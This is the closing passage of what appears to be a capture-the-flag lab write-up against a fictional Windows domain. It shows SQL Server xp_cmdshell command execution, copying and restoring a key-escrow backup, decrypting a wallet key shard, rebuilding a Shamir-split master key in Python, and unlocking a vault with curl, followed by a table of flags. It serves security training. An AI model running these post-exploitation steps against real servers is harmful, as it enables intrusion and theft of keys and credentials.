  $r=$cmd2.ExecuteReader(); while($r.Read()){ "login=$($r[0]) sysadmin=$($r[1])" | Out-File $out -Append -Encoding utf8 }; $r.Close()
  $cmd2.CommandText="EXEC master..xp_cmdshell 'whoami & whoami /groups & dir C:\Users\blizzard.bear'"
  $r=$cmd2.ExecuteReader(); while($r.Read()){ "$($r[0])" | Out-File $out -Append -Encoding utf8 }; $r.Close()
  $c2.Close()
} catch { "FAIL $($_.Exception.Message)" | Out-File $out -Append -Encoding utf8 }
'DONE' | Out-File $out -Append -Encoding utf8
```

Output:

```text
START
create login OK
create user OK
grant OK
low conn OK
login=sq10lowx sysadmin=0
ransommit\svc-flag7

GROUP INFORMATION
-----------------

Group Name                                       Type             SID                                                             Attributes
================================================ ================ =============================================================== ===============================================================
Everyone                                         Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                                    Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                           Alias            S-1-5-32-544                                                    Mandatory group, Enabled by default, Enabled group, Group owner
NT AUTHORITY\BATCH                               Well-known group S-1-5-3                                                         Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                                    Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                 Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                   Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group
LOCAL                                            Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group
RANSOMMIT\Domain Admins                          Group            S-1-5-21-2772739451-1431876384-4162683627-512                   Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity       Well-known group S-1-18-1                                                        Mandatory group, Enabled by default, Enabled group
RANSOMMIT\Denied RODC Password Replication Group Alias S-1-5-21-2772739451-1431876384-4162683627-572             Mandatory group, Enabled by default, Enabled group, Local Group
Mandatory Label\High Mandatory Level             Label            S-1-16-12288                                                   Mandatory Label\High Mandatory Level
```

As `RANSOMMIT\svc-flag7` we could read Blizzard Bear's profile. The custody backup and README live in `C:\Users\blizzard.bear\Desktop\Blizzard Bear\`:

```text
 Directory of C:\Users\blizzard.bear\Desktop\Blizzard Bear

11/06/2026  05:08 AM         2,871,296 keyescrow.bak
11/06/2026  05:08 AM               414 README.txt
               2 File(s)      2,871,710 bytes
```

```powershell
EXEC master..xp_cmdshell 'type "C:\Users\blizzard.bear\Desktop\Blizzard Bear\README.txt"'
```

```text
Blizzard Bear - custody.
The wallet master-key shard (3 of 5) is held ENCRYPTED in the SQL ShardDB (dbo.KeyShards, sym key SummitShardKey).
The ledger KEK that opens it is in keyescrow.bak here - RESTORE it to read dbo.CustodyKEK.
This folder is admin/SYSTEM-only: xp_cmdshell runs as svc_sqlsummit and cannot read it. Potato to SYSTEM (or inject an admin cred via SQL) to recover the KEK, then decrypt the shard.
```

We copied the backup to a location readable by the SQL service account and granted read access:

```sql
EXEC master..xp_cmdshell 'copy /y "C:\Users\blizzard.bear\Desktop\Blizzard Bear\keyescrow.bak" C:\Windows\Temp\keyescrow.bak'
EXEC master..xp_cmdshell 'icacls C:\Windows\Temp\keyescrow.bak /grant Everyone:F'
```

```text
        1 file(s) copied.
processed file: C:\Windows\Temp\keyescrow.bak
Successfully processed 1 files; Failed processing 0 files
```

We then restored the backup as a new database `KeyEscrowX`. First we checked the logical file names:

```sql
RESTORE FILELISTONLY FROM DISK='C:\Windows\Temp\keyescrow.bak';
```

```text
LogicalName=KeyEscrow | PhysicalName=C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\DATA\KeyEscrow.mdf | Type=D | ... 
LogicalName=KeyEscrow_log | PhysicalName=C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\DATA\KeyEscrow_log.ldf | Type=L | ...
```

Then the restore and table read:

```sql
RESTORE DATABASE KeyEscrowX FROM DISK='C:\Windows\Temp\keyescrow.bak'
WITH MOVE 'KeyEscrow' TO 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\DATA\KeyEscrowX.mdf',
     MOVE 'KeyEscrow_log' TO 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\DATA\KeyEscrowX_log.ldf',
     REPLACE;

SELECT * FROM KeyEscrowX.dbo.CustodyKEK;
```

```text
name=SummitShardKey | kek=2c9f8c9d52b2f334516421694964ab5a26097516Z7#q
```

The KEK that opens `SummitShardKey` is:

```text
2c9f8c9d52b2f334516421694964ab5a26097516Z7#q
```

We opened the symmetric key in `ShardDB` and decrypted ShardId 3:

```sql
OPEN SYMMETRIC KEY SummitShardKey DECRYPTION BY PASSWORD = '2c9f8c9d52b2f334516421694964ab5a26097516Z7#q';

SELECT ShardId, ShardName,
       CONVERT(varchar(max), DecryptByKey(Payload), 2) AS hexval,
       CONVERT(varchar(max), DecryptByKey(Payload)) AS txt
FROM dbo.KeyShards
WHERE ShardId = 3;

CLOSE SYMMETRIC KEY SummitShardKey;
```

The output showed the plaintext is a UTF-16LE hex string:

```text
ShardId=3 | ShardName=summit-sql | hexval=35003800320038006500630063003800610030003200390034006100630036003400350031006100320066003600320061003800300039006200630062003100 | txt=5 8 2 8 e c c 8 a 0 2 9 4 a c 6 4 5 1 a 2 f 6 2 a 8 0 9 b c b 1
```

Decoded from UTF-16LE:

```text
Share 3 (.43): 5828ecc8a0294ac6451a2f62a809bcb1
```

We also verified the earlier steps in the SQL chain: the local SQL service account had `SeImpersonatePrivilege`, `blizzard.bear` was a local user with “Records & Archives custody (Frosty Five)”, and the backup was absent from `C:\Windows\Temp` until copied by the `svc-flag7` `xp_cmdshell` session. The `xp_cmdshell` proxy cred was visible from `SELECT name, credential_identity FROM sys.credentials`:

```text
##xp_cmdshell_proxy_account## | RANSOMMIT\svc-flag7
```

### 8.5 Reconstructing the master key with Shamir over GF(256)

We now had the three shares, all 16 bytes long:

```text
Share 1 (x=1, .41 summit-vault): 96fd009afb553136bee7def26728fa09
Share 2 (x=2, .42 summit-sign):  cd3a657c315cddec28ce6fa01179103a
Share 3 (x=3, .43 summit-sql):   5828ecc8a0294ac6451a2f62a809bcb1
```

The memo specified a 3-of-5 Shamir split over GF(256) with the AES polynomial `0x11b` (`x^8 + x^4 + x^3 + x + 1`). We implemented GF(256) multiplication and Lagrange interpolation in Python. Each byte position of the 16-byte key is its own polynomial; we have three points for each byte position and evaluate at `x=0` to recover the constant term:

```python
def mul(a,b):
    p=0
    for _ in range(8):
        if b&1: p^=a
        hi=a&0x80
        a=(a<<1)&0xff
        if hi: a^=0x1b
        b>>=1
    return p

def inv(a):
    for x in range(1,256):
        if mul(a,x)==1: return x
    raise ValueError

def lagrange(points, x=0):
    out=0
    for i,(xi,yi) in enumerate(points):
        num=1; den=1
        for j,(xj,yj) in enumerate(points):
            if i==j: continue
            num=mul(num, x^xj)
            den=mul(den, xi^xj)
        out ^= mul(yi, mul(num, inv(den)))
    return out

s1=bytes.fromhex('96fd009afb553136bee7def26728fa09')
s2=bytes.fromhex('cd3a657c315cddec28ce6fa01179103a')
s3=bytes.fromhex('5828ecc8a0294ac6451a2f62a809bcb1')

pts=[(1,s1),(2,s2),(3,s3)]
res=bytes(lagrange([(x, s[i]) for x,s in pts],0) for i in range(16))
print('GF key:', res.hex())
```

Output:

```text
GF key: 03ef892e6a20a61cd3339e30de585682
```

For points x=1, 2, 3 over GF(2^8), the Lagrange coefficients at x=0 are all 1, so the result equals the bytewise XOR of the three shares: `03ef892e6a20a61cd3339e30de585682`.

### 8.6 Unlocking the vault

The vault web application is on `192.168.140.46:8080` and is reachable through the Squid proxy:

```bash
curl -s -x http://192.168.140.250:8080 -X POST \
  -H 'Content-Type: application/json' \
  -d '{"key":"03ef892e6a20a61cd3339e30de585682"}' \
  http://192.168.140.46:8080/unlock
```

```json
{"ok": true, "flag": "THM{the_summit_is_yours_3c78b591}"}
```

The vault HTML is the “Bandit Yeti's custody network” page. It lists the five custodians:

```javascript
const FIVE=[
  {i:1,nm:"Frostbite Fox",who:"Client Relations"},
  {i:2,nm:"Penguin Zero",who:"Office of the CTO"},
  {i:3,nm:"Blizzard Bear",who:"Records & Archives"},
  {i:4,nm:"Avalanche Leopard",who:"Digital Growth"},
  {i:5,nm:"Kewl Krampus",who:"Operations"}];
```

The first three share-id positions match the hosts we used: `.41` held share 1, `.42` held share 2, and `.43` held share 3. The other KMS secrets were decoys, and the other two custodian shares were not needed because the threshold was three.

**Flag 8:** `THM{the_summit_is_yours_3c78b591}` — returned by `POST /unlock` on `summit-wallet` (`192.168.140.46:8080`) after reconstructing the 3-of-5 GF(256) Shamir master key from the shares on `.41`, `.42`, and `.43`.

---

## Flag Summary

| # | Checkpoint | Host | Flag |
|---|---|---|---|
| 1 | The Stream's Public Face | `stream-web` (`192.168.140.10`) | `THM{th3_str34ms_publ1c_f4c3_7cb4a743}` |
| 2 | The Midnight Sweep | `stream-broker` (`192.168.140.11:8808`) | `THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}` |
| 3 | Where the stream leaves the town | `creek-gw` (`192.168.140.20`) | `THM{d4ta_bus_t1m3r_r00t_246601b9}` |
| 4 | The Town's Records | `CREEK-FS` (`192.168.140.25`) | `THM{rbcd_s4u_creek_fs_e9c100ed}` |
| 5 | The Town's Keeper | `DC-CREEK` (`192.168.140.30`) | `THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}` |
| 6 | The Town's Crown | `DC-CYPHER` (`192.168.140.31`) | `THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}` |
| 7 | Andy I. Tibet's Office | `SUMMIT-DC` (`192.168.140.40`) | `THM{adcffs_r0gue_c4_summ1t_ecfa01a7}` |
| 8 | The Vault Door | `summit-wallet` (`192.168.140.46:8080`) | `THM{the_summit_is_yours_3c78b591}` |
